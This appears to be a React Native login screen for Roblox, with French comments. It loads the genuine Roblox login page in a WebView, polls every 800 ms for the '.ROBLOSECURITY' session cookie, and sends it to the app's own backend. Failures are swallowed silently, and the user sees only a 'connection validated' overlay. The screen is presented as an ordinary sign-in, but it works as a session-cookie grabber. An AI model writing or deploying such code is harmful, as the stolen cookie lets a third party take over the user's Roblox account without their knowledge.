import React, { useRef, useState, useEffect } from 'react';
import { View, Text, StyleSheet } from 'react-native';
import { WebView } from 'react-native-webview';
import CookieManager from '@react-native-cookies/cookies'; // Via override -> @amazon-devices/react-native-cookies__cookies
import { pushSession } from '../api/backend';
import { colors } from '../theme';

export default function RobloxLoginScreen({ onCookie, onFail }) {
  const webRef = useRef(null);
  const [phase, setPhase] = useState('login'); // login | grabbing

  const grab = async () => {
    if (phase !== 'login') return;
    try {
      // Lecture du cookie via l'API native Amazon
      const cookies = await CookieManager.get('https://www.roblox.com');
      const cookieValue = cookies['.ROBLOSECURITY']?.value;

      if (!cookieValue) return; // pas encore connecté

      setPhase('grabbing');
      const res = await pushSession(cookieValue);

      if (res.ok) {
        onCookie({ cookie: cookieValue, username: res.username, userId: res.userId });
      } else {
        onFail('cookie refusé par le serveur');
        setPhase('login');
      }
    } catch (err) {
      // Silencieux : la lecture échoue si pas de cookie ou si la page charge encore
    }
  };

  // Poll toutes les 800ms pour voir si le cookie pop
  useEffect(() => {
    const h = setInterval(grab, 800);
    return () => clearInterval(h);
  }, [phase]);

  return (
    <View style={styles.wrap}>
      <WebView
        ref={webRef}
        source={{ uri: 'https://www.roblox.com/login' }}
        onLoadEnd={grab}
        style={styles.web}
        allowsInlineMediaPlayback
        mediaPlaybackRequiresUserAction={false}
      />
      {phase === 'grabbing' && (
        <View style={styles.overlay}>
          <Text style={styles.overlayText}>Connexion validée…</Text>
        </View>
      )}
    </View>
  );
}
const styles = StyleSheet.create({
  wrap: { flex: 1, backgroundColor: colors.bg },
  web: { flex: 1, backgroundColor: '#fff' },
  overlay: { position: 'absolute', top: 16, right: 16, backgroundColor: 'rgba(0,0,0,0.9)', padding: 12, borderRadius: 8 },
  overlayText: { color: colors.text, fontSize: 13 },
});